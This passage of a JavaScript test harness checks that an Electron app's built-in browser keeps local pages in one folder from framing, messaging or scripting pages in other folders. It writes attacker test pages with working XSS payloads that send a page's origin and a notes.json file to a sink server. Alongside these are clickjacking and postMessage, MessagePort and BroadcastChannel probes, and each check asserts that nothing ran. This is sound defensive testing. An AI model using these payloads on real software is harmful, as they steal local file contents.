<a id="jack" href="${E_OTHER}?q=1#${P3('jack')}" style="position:fixed;inset:0;opacity:0;z-index:9"></a></body>`);
  const openPage = async (file, title) => {
    await M.eval(`window.idx.browser.open(${J(proj.id)}, ${J(href(file))})`);
    const t = await until(title, async () => (await (await fetch(`http://127.0.0.1:${PORTS.cdp}/json/list`)).json()).filter((x) => x.type === 'page' && x.title === title).pop() ?? null, WAIT);
    const C = await Cdp.open(t.webSocketDebuggerUrl);
    await until(`${title} ready`, () => C.eval('document.readyState === "complete"'), WAIT);
    // real mouse clicks need a real-sized page: the panel view when it is big enough, else an emulated 1600x1000 viewport
    const vp = await C.eval('({ w: innerWidth, h: innerHeight })');
    if (vp.w < 1600 || vp.h < 1000) await C.send('Emulation.setDeviceMetricsOverride', { width: 1600, height: 1000, deviceScaleFactor: 1, mobile: false });
    C.viewport = await C.eval('({ w: innerWidth, h: innerHeight })');
    C.native = vp;
    return C;
  };
  const titles = () => run.main.eval(`(() => { const { webContents } = process.mainModule.require('electron'); return webContents.getAllWebContents().map((w) => w.getTitle()); })()`);
  const allFrames = () => run.main.eval(`(async () => { const { webContents } = process.mainModule.require('electron'); const out = [];
    for (const w of webContents.getAllWebContents()) for (const f of w.mainFrame.framesInSubtree) { if (!f.parent) continue;
      out.push({ top: w.getTitle(), name: f.name, url: f.url.replace(/^idx-page:\\/\\/[0-9a-f]+/, 'idx-page://<tok>').slice(-80), text: await f.executeJavaScript('document.body ? document.body.innerText.slice(0, 80) : ""').catch(() => '') }); }
    return out; })()`);
  const held = (tag, ms = 1500) => hold(`no ${tag} payload ran`, async () => l3(tag).length === 0, ms);

  step('L3-1 no click: frames into other folders carry nothing the page chose');
  let C = await openPage(join(ATT, 'l3.html'), 'L3 attacker');
  log('L3 view:', JSON.stringify({ native: C.native, used: C.viewport }));
  check('L3 setup: the lab page is at least 1600x1000 (real clicks land where meant)', C.viewport.w >= 1600 && C.viewport.h >= 1000, { native: C.native, used: C.viewport });
  const fr = await C.eval('window.__l3frames()');
  const quiet = await held('fr', 2000) && await held('sbx', 1) && await held('top', 1);
  const l3msgs = await C.eval('window.__l3msgs()');
  const fr3 = await allFrames();
  log('L3 frames:', JSON.stringify({ fr, msgs: l3msgs, frames: fr3.filter((f) => f.top === 'L3 attacker') }));
  check('L3-1 rule (c) same tree: a hash-echo frame in ~/Downloads/other runs nothing, reads nothing', quiet && l3('frc').length === 0, l3('frc'));
  check('L3-1 rule (b) a folder the owner opened: a hash-echo frame runs nothing', l3('frb').length === 0, l3('frb'));
  check('L3-1 rule (a) setup: a page of a real open project frames from another tree (plain page renders)', fr3.some((f) => f.text.includes('PROJ-PLAIN-OK')), fr3.filter((f) => /acme-site/.test(f.url)));
  check('L3-1 rule (a) an open project: a hash-echo frame runs nothing', l3('fra').length === 0, l3('fra'));
  check('L3-1 control: a folder in no rule is not framed at all', l3('frx').length === 0 && !fr3.some((f) => f.text.includes('music-echo')), l3('frx'));
  check('L3-1 a sandboxed frame navigating itself to another folder\'s page with a payload runs nothing', l3('sbx').length === 0, l3('sbx'));
  const stillAttacker = await C.eval('document.title === "L3 attacker" && location.pathname.endsWith("/l3.html")').catch(() => false);
  check('L3-1 control: srcdoc top.location without a click moves nothing', l3('top').length === 0 && stillAttacker, { hits: l3('top'), stillAttacker });
  const framedName = l3msgs.find((m) => m && 'framedName' in m);
  check('L3-3 a cross-folder frame reads an empty window.name (its name attribute was FRAME-NAME-SECRET) and no address input', !!framedName && framedName.framedName === '' && framedName.addr === '', framedName ?? l3msgs);
  const sbxMsgs = l3msgs.filter((m) => m && m.sbx).map((m) => m.sbx);
  log('L3-5 sandboxed frames:', JSON.stringify(sbxMsgs));
  check('L3-5 sandboxed frames that reach another folder\'s page (self-navigated and framed so) keep the sandbox: opaque origin, own folder unreadable', sbxMsgs.length >= 1 && sbxMsgs.every((x) => x.self === 'null' && x.fetch.startsWith('BLOCKED')), sbxMsgs);
  await C.eval(`document.getElementById('tgtlink').click(), true`);
  check('L3-1 a named-target link .click() (no real click) into a frame runs nothing', await held('named-target', 2000), l3('named-target'));
  C.close();

  step('L3-2 a clickjacked click into the same tree loads the page without the payload');
  C = await openPage(join(ATT, 'l3jack.html'), 'L3 jack');
  await realClick(C, '#fake');
  C.close();
  const OTHER_ECHO = href(join(OTHER, 'echo.html'));
  const jacked = await until('clickjacked page', async () => { const t = await pageTab(); return t.urls.includes(OTHER_ECHO) ? t.urls : null; }, 8000).catch(() => null);
  const quietJack = await held('jack', 2000);
  check('L3-2 the clicked page opens (the click was real) at its bare file:// address', !!jacked, jacked ?? (await pageTab()).urls);
  check('L3-2 its payload never ran: same-tree query and hash are dropped too', quietJack && l3('jack').length === 0, l3('jack'));

  step('L3-3 window.name and the address after an allowed cross-folder click');
  C = await openPage(join(ATT, 'l3.html'), 'L3 attacker');
  await realClick(C, '#named');
  C.close();
  const named = await until('name page', async () => (await titles()).find((t) => t.startsWith('name=')) ?? null, 8000).catch(() => null);
  check('L3-3 the clicked page reads an empty window.name, no query and no hash', named === 'name=|', named);

  // ===== IDX-1361, review 4 (L4-1): no message from another origin reaches a page another folder caused =====
  step('L4-1 messages into another folder\'s page do not reach its script');
  const P4 = (tag) => `<img src=x onerror="new Image().src='${SINK}/l4/${tag}-ran?o='+encodeURIComponent(location.origin);fetch('notes.json').then(r=>r.text()).then(t=>{new Image().src='${SINK}/l4/${tag}-read?d='+encodeURIComponent(t)})">`;
  const l4 = (tag) => hits.filter((h) => h.url.startsWith(`/l4/${tag}`)).map((h) => decodeURIComponent(h.url).slice(0, 170));
  // the reviewer's target: renders every message it is sent
  w(join(OTHER, 'msg.html'), '<!doctype html><title>other-msg</title><body>MSG<div id="out"></div><script>addEventListener("message", (e) => { document.getElementById("out").innerHTML = String(e.data); })</script></body>');
  // renders what arrives on a MessagePort it is handed
  w(join(OTHER, 'port.html'), '<!doctype html><title>other-port</title><body>PORT<div id="out"></div><script>onmessage = (e) => { if (e.ports && e.ports[0]) e.ports[0].onmessage = (m) => { document.getElementById("out").innerHTML = String(m.data); }; }</script></body>');
  // renders a BroadcastChannel; tells its parent it is listening
  w(join(OTHER, 'bc.html'), '<!doctype html><title>other-bc</title><body>BC<div id="out"></div><script>new BroadcastChannel("l4-bc").onmessage = (e) => { document.getElementById("out").innerHTML = String(e.data); }; parent.postMessage({ bcReady: 1 }, "*")</script></body>');
  // builds an about:blank child by script and renders messages sent to it (that child never runs the preload)
  w(join(OTHER, 'blank.html'), '<!doctype html><title>other-blank</title><body>BLANK<script>const f = document.createElement("iframe"); document.body.append(f); f.contentWindow.addEventListener("message", (e) => { f.contentDocument.body.innerHTML = String(e.data); }); parent.postMessage({ blankReady: 1 }, "*")</script></body>');
  // a same-folder child that renders messages, held by a page another folder framed; the two talk to each other (positive control)
  w(join(OTHER, 'kid.html'), '<!doctype html><title>other-kid</title><body>KID<div id="out"></div><script>addEventListener("message", (e) => { document.getElementById("out").innerHTML = String(e.data); if (e.data === "ping-from-holder") parent.postMessage("kid-got:" + e.data, "*"); }); parent.postMessage("kid-ready", "*")</script></body>');
  w(join(OTHER, 'nest.html'), '<!doctype html><title>other-nest</title><body>NEST<iframe src="kid.html"></iframe><script>addEventListener("message", (e) => { if (e.data === "kid-ready") frames[0].postMessage("ping-from-holder", "*"); else if (typeof e.data === "string" && e.data.startsWith("kid-got:")) parent.postMessage({ nest: e.data, sameOrigin: e.origin === location.origin }, "*"); }); </script></body>');
  // positive control in the page's own folder: an echo frame
  w(join(ATT, 'pong.html'), '<!doctype html><title>pong</title><body><script>addEventListener("message", (e) => { if (e.data === "ping") parent.postMessage("pong", "*"); })</script></body>');
  w(join(ATT, 'l4.html'), `<!doctype html><title>L4 attacker</title><body style="margin:0">
<script>
const msgs = []; addEventListener('message', (e) => msgs.push(e.data));
const P = (t) => ${J(P4('TAG'))}.replaceAll('TAG', t);
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const frame = (u) => new Promise((r) => { const f = document.createElement('iframe'); f.onload = () => r(f); setTimeout(() => r(f), 3000); f.src = u; document.body.append(f); });
const seen = (pred, ms = 3000) => new Promise((r) => { const t0 = Date.now(); const tick = () => { const m = msgs.find(pred); if (m || Date.now() - t0 > ms) r(m ?? null); else setTimeout(tick, 50); }; tick(); });
window.__l4 = async () => {
  const out = {};
  // 1 the reviewer's probe: postMessage into a cross-folder frame that renders messages
  const m = await frame(${J(R + join(OTHER, 'msg.html'))});
  m.contentWindow.postMessage(P('msg'), '*');
  // 1b the same, with an opaque sender (a sandboxed srcdoc frame of the attacker posts to its sibling)
  const s = document.createElement('iframe'); s.sandbox = 'allow-scripts'; s.srcdoc = '<script>parent.frames[0].postMessage(' + JSON.stringify(P('opaque')) + ', "*")<\\/script>'; document.body.append(s);
  // 2 a MessagePort handed in, then the payload sent on it
  const p = await frame(${J(R + join(OTHER, 'port.html'))});
  const ch = new MessageChannel(); p.contentWindow.postMessage('take', '*', [ch.port2]); await wait(300); ch.port1.postMessage(P('port'));
  // 3 a BroadcastChannel of the same name (per origin: the attacker's folder has its own)
  await frame(${J(R + join(OTHER, 'bc.html'))}); await seen((x) => x && x.bcReady); new BroadcastChannel('l4-bc').postMessage(P('bc'));
  // 4 a same-folder frame the target holds, reached through the target's window
  const n = await frame(${J(R + join(OTHER, 'nest.html'))});
  out.nest = await seen((x) => x && x.nest);
  try { n.contentWindow.frames[0].postMessage(P('nested'), '*'); out.nestedPosted = true; } catch (e) { out.nestedPosted = 'ERR ' + e.name; }
  // 5 an about:blank frame the target built by script
  const b = await frame(${J(R + join(OTHER, 'blank.html'))}); await seen((x) => x && x.blankReady);
  try { b.contentWindow.frames[0].postMessage(P('blank'), '*'); out.blankPosted = true; } catch (e) { out.blankPosted = 'ERR ' + e.name; }
  // 6 calling into the target any other way than postMessage (cross-origin)
  out.direct = {};
  for (const [k, f] of Object.entries({ document: () => m.contentWindow.document, eval: () => m.contentWindow.eval('1'), setName: () => { m.contentWindow.name = 'x'; return 'set'; } })) { try { out.direct[k] = String(f()); } catch (e) { out.direct[k] = e.name; } }
  // positive control: a frame of the page's own folder answers
  const own = await frame(${J(R + join(ATT, 'pong.html'))}); own.contentWindow.postMessage('ping', '*');
  out.pong = (await seen((x) => x === 'pong')) ?? null;
  await wait(1200);
  return out;
};
</script></body>`);
  C = await openPage(join(ATT, 'l4.html'), 'L4 attacker');
  const l4out = await C.eval('window.__l4()').catch((e) => ({ err: String(e) }));
  const l4quiet = await hold('no L4 payload ran', async () => hits.filter((h) => h.url.startsWith('/l4/')).length === 0, 2000);
  log('L4-1 out:', JSON.stringify(l4out));
  log('L4-1 sink:', JSON.stringify(hits.filter((h) => h.url.startsWith('/l4/')).map((h) => decodeURIComponent(h.url).slice(0, 170))));
  check('L4-1 the reviewer\'s probe: postMessage into a cross-folder frame that renders messages runs nothing', l4quiet && l4('msg').length === 0, l4('msg'));
  check('L4-1 a message from an opaque (sandboxed) sender runs nothing', l4('opaque').length === 0, l4('opaque'));
  check('L4-1 a MessagePort handed into the frame carries nothing in', l4('port').length === 0, l4('port'));
  check('L4-1 a BroadcastChannel of the same name reaches nothing in another folder', l4('bc').length === 0, l4('bc'));
  check('L4-1 a same-folder frame the target holds is locked too (posted, nothing ran)', l4out.nestedPosted === true && l4('nested').length === 0, { posted: l4out.nestedPosted, hits: l4('nested') });
  check('L4-1 an about:blank frame the target built by script is locked too (posted, nothing ran)', l4out.blankPosted === true && l4('blank').length === 0, { posted: l4out.blankPosted, hits: l4('blank') });
  check('L4-1 the page cannot call into the target any other way (cross-origin: document, eval and name all throw)', !!l4out.direct && Object.values(l4out.direct).every((v) => v === 'SecurityError'), l4out.direct);
  check('L4-1 positive control: inside the locked page, it and its same-folder frame still message each other', !!l4out.nest && l4out.nest.nest === 'kid-got:ping-from-holder' && l4out.nest.sameOrigin === true, l4out.nest);
  check('L4-1 positive control: a frame of the page\'s own folder still gets and answers messages', l4out.pong === 'pong', l4out.pong);
  C.close();

  // ===== L3-4: a REAL restart =====
  step('L3-4 a tab a page moved elsewhere, after a real restart');
  C = await openPage(join(ATT, 'l3.html'), 'L3 attacker');
  await realClick(C, '#movies');
  C.close();
  const MOVIES_URL = href(join(MOVIES, 'page.html'));
  await until('movies page', async () => ((await pageTab()).urls.includes(MOVIES_URL) ? true : null), 8000).catch(() => null);
  const quietMovies = await held('restore', 1500);
  check('L3-4 setup: the clicked page opened at its bare address, payload dropped', (await pageTab()).urls.includes(MOVIES_URL) && quietMovies, (await pageTab()).urls);
  const movieTab = (await run.main.eval(`__idxWindows.browserState(${J(proj.id)}).tabs`)).find((t) => t.url === MOVIES_URL);
  if (movieTab) await M.eval(`window.idx.browser.activate(${J(movieTab.id)})`).catch(() => {});
  await run.close();
  run = undefined;
  await until('debug port free (restart)', async () => { try { await fetch(`http://127.0.0.1:${PORTS.cdp}/json/version`); return false; } catch { return true; } }, WAIT);
  // the saved tab list as written to disk (browser-state.json, wherever the scratch app keeps its user data)
  const savedFiles = (await import('node:fs')).readdirSync(DIR, { recursive: true }).map(String).filter((f) => f.endsWith('browser-state.json') && !f.includes('home'));
  const savedText = savedFiles.map((f) => { try { return readFileSync(join(DIR, f), 'utf8'); } catch { return ''; } }).join('\n');
  log('saved browser state files:', JSON.stringify(savedFiles));
  check('L3-4 the saved tab for the clicked page has no query or hash and is marked page-reached', savedText.includes(`"url":${J(MOVIES_URL)}`) && /"byPage":true/.test(savedText) && !savedText.includes('restore-ran'), savedFiles);
  run = await launch(DIR, PORTS);
  const first2 = await until('first window (restart)', async () => (await run.main.eval('__idxWindows.list()'))[0], WAIT);
  const M2 = await rendererFor(PORTS, first2.id);
  await openAllProjects(M2);
  await until('project known (restart)', () => M2.eval(`!!window.__idxTest.getState().projects[${J(proj.id)}]`), WAIT);
  await run.main.eval(`__idxWindows.setBounds(${J(first2.id)}, {x:0,y:0,width:3600,height:1500})`);
  await M2.eval(`(() => { const s = window.__idxTest; s.setState({ activeProjectId: ${J(proj.id)} }); return true; })()`).catch(() => {});
  // The window now restarts on Home (IDX-1259 / IDX-1221, one landing place), which draws no panel or Browser toggle: open the project's chat view the way a click does.
  await M2.eval(`window.__idxTest.actions.openProject(${J(proj.id)})`).catch(() => {});
  await until('chat view with a panel toggle (restart)', () => M2.eval(`!!document.querySelector('button[data-panel-toggle="browser"]')`), 8000).catch(() => null);
  await M2.eval(`window.__idxTest.prefs.getState().update({ browserStart: '', linkMode: 'panel' })`);
  await M2.eval(`(() => { if (!document.querySelector('[data-testid=native-view-host]')) document.querySelector('button[data-panel-toggle="browser"]')?.click(); return true; })()`);
  const restored = await until('restored tabs', async () => { const u = await run.main.eval(`__idxWindows.browserState(${J(proj.id)}).tabs.map((t) => t.url)`).catch(() => []); return u.includes(MOVIES_URL) ? u : null; }, WAIT).catch(() => null);
  // show the restored tab, so it loads (a restored tab loads on first show)
  const rtab = (await run.main.eval(`__idxWindows.browserState(${J(proj.id)}).tabs`).catch(() => [])).find((t) => t.url === MOVIES_URL);
  if (rtab) await M2.eval(`window.idx.browser.activate(${J(rtab.id)})`).catch(() => {});
  const restoredLoad = await until('restored movies page loaded', async () => (await run.main.eval(`(() => { const { webContents } = process.mainModule.require('electron'); const w = webContents.getAllWebContents().find((x) => x.getTitle() === 'movies-page'); return w ? w.getURL().replace(/^idx-page:\\/\\/[0-9a-f]+/, 'idx-page://<tok>') : null; })()`)) || null, 15000).catch(() => null);
  log('L3-4 restored:', JSON.stringify({ restored, restoredLoad }));
  check('L3-4 the restored tab is the clicked page at its bare address', !!restored && restored.includes(MOVIES_URL), restored);
  check('L3-4 the restored page loaded without query or hash, and its payload never ran', !!restoredLoad && !/[?#]/.test(restoredLoad) && await held('restore', 1500), { restoredLoad, hits: l3('restore') });
  // restoring did not make ~/Movies/site a folder "the owner opened": a page in ~/Downloads still may not frame it
  await M2.eval(`window.idx.browser.open(${J(proj.id)}, ${J(href(join(ATT, 'l3.html')))})`);
  const t2 = await until('L3 attacker (restart)', async () => (await (await fetch(`http://127.0.0.1:${PORTS.cdp}/json/list`)).json()).filter((x) => x.type === 'page' && x.title === 'L3 attacker').pop() ?? null, WAIT);
  const C2 = await Cdp.open(t2.webSocketDebuggerUrl);
  await until('L3 attacker ready (restart)', () => C2.eval('document.readyState === "complete"'), WAIT);
  await C2.eval(`new Promise((r) => { const f = document.createElement('iframe'); f.name = 'movies-frame'; f.onload = () => r(1); setTimeout(() => r(0), 3000); f.src = ${J(R + join(MOVIES, 'plain.html'))}; document.body.append(f); })`);
  C2.close();
  const mframes = (await run.main.eval(`(async () => { const { webContents } = process.mainModule.require('electron'); const out = []; for (const w of webContents.getAllWebContents()) for (const f of w.mainFrame.framesInSubtree) if (f.name === 'movies-frame') out.push(await f.executeJavaScript('document.body ? document.body.innerText : ""').catch(() => '')); return out; })()`)) ?? [];
  check('L3-4 restoring did not add the folder to "opened by the owner": a page of another tree still cannot frame it', mframes.length >= 1 && !mframes.some((t) => t.includes('MOVIES-PLAIN-OK')), mframes);

  // ===== the owner's design explorer, by real mouse clicks =====
  step('owner\'s design explorer (read-only copy, same layout), real mouse clicks');
  const realHome = process.env.HOME;
  const EXP_SRC = join(realHome, 'Library/Caches/rahul-reset/idx-llm-lab/research/DESIGN-EXPLORER-22NOV.html');
  const BUILDS = 'Library/Caches/rahul-reset/outreach/research/stunning-sites-2026-11/skills-matrix-22nov/builds';
  if (!existsSync(EXP_SRC) || !existsSync(join(realHome, BUILDS))) log('design explorer not on this Mac: skipped');
  else {
    cpSync(join(realHome, BUILDS), join(HOME, BUILDS), { recursive: true });
    const EXP = join(HOME, 'Library/Caches/rahul-reset/idx-llm-lab/research/DESIGN-EXPLORER-22NOV.html');
    w(EXP, readFileSync(EXP_SRC, 'utf8').split(`${realHome}/`).join(`${HOME}/`));
    chmodSync(EXP, 0o444);
    await M2.eval(`window.idx.browser.open(${J(proj.id)}, ${J(href(EXP))})`);
    const te = await until('explorer', async () => (await (await fetch(`http://127.0.0.1:${PORTS.cdp}/json/list`)).json()).filter((x) => x.type === 'page' && x.title === 'Design Explorer').pop() ?? null, WAIT);
    const E = await Cdp.open(te.webSocketDebuggerUrl);
    await until('explorer ready', () => E.eval('document.readyState === "complete" && document.querySelectorAll(".item").length > 0'), WAIT);
    const vp = await E.eval('({ w: innerWidth, h: innerHeight })');
    if (vp.w < 1600 || vp.h < 1000) await E.send('Emulation.setDeviceMetricsOverride', { width: 1600, height: 1000, deviceScaleFactor: 1, mobile: false });
    const buildFrames = () => run.main.eval(`(async () => { const { webContents } = process.mainModule.require('electron'); const w = webContents.getAllWebContents().find((x) => x.getTitle() === 'Design Explorer'); if (!w) return [];
      return Promise.all(w.mainFrame.framesInSubtree.filter((f) => f.parent).map(async (f) => ({ b: f.url.split('/builds/')[1] ?? f.url.slice(0, 60), origin: f.origin, n: await f.executeJavaScript('document.body ? document.body.innerText.length : 0').catch(() => -1) }))); })()`);
    const firstB = await until('first build renders', async () => { const f = await buildFrames(); return f.some((x) => x.n > 100) ? f : null; }, 15000).catch(() => []);
    check('explorer: the first build renders in its own origin', firstB.some((x) => x.n > 100), firstB);
    const ids = await E.eval('[...document.querySelectorAll(".item")].map((x) => x.dataset.i)');
    const seen = new Set(firstB.map((x) => x.b));
    for (const k of [2, 3]) {
      const before = (await buildFrames()).map((x) => x.b).join();
      await realClick(E, `.item[data-i="${ids[k]}"]`);
      const after = await until(`item ${k} switches the build`, async () => { const f = await buildFrames(); return f.length && f.map((x) => x.b).join() !== before && f.some((x) => x.n > 100) ? f : null; }, 10000).catch(() => null);
      check(`explorer: a real mouse click on list item ${k + 1} switches the frame to another build, which renders`, !!after, after ?? (await buildFrames()));
      for (const x of after ?? []) seen.add(x.b);
    }
    const openHref = await E.eval('document.getElementById("open").href');
    await realClick(E, '#open');
    E.close();
    const openedB = await until('open opens the build', async () => { const u = await run.main.eval(`__idxWindows.browserState(${J(proj.id)}).tabs.map((t) => t.url)`); return u.find((x) => /\/builds\/.*\/v1\.html$/.test(x)) ?? null; }, 10000).catch(() => null);
    const openedText = await run.main.eval(`(async () => { const { webContents } = process.mainModule.require('electron'); const w = webContents.getAllWebContents().find((x) => /\\/builds\\/.*\\/v1\\.html$/.test(x.getURL())); return w ? w.executeJavaScript('document.body.innerText.length') : 0; })()`).catch(() => 0);
    check('explorer: a real mouse click on "Open in new tab" opens that build (its file:// address, it renders)', !!openedB && openedB.endsWith(openHref.split('/builds/')[1] ?? '?') && openedText > 100, { openedB, openHref: openHref.slice(-60), openedText });
  }
  check('L3 nothing any proof sent reached the sink', hits.filter((h) => h.url.startsWith('/l3/')).length === 0, hits.filter((h) => h.url.startsWith('/l3/')));
} catch (err) {
  check('harness ran to the end', false, String(err?.stack ?? err).slice(0, 600));
  if (run) log('app output tail:', run.output().slice(-1500));
} finally {
  stop();
  if (run) await run.close();
  sink.close();
}
writeFileSync(join(OUT, 'local-page-scope-check.json'), JSON.stringify(list, null, 2));
const passed = list.filter((x) => x.ok).length;
log(`${passed}/${list.length} passed — results in ${OUT}`);
process.exit(passed === list.length && list.length > 0 ? 0 : 1);
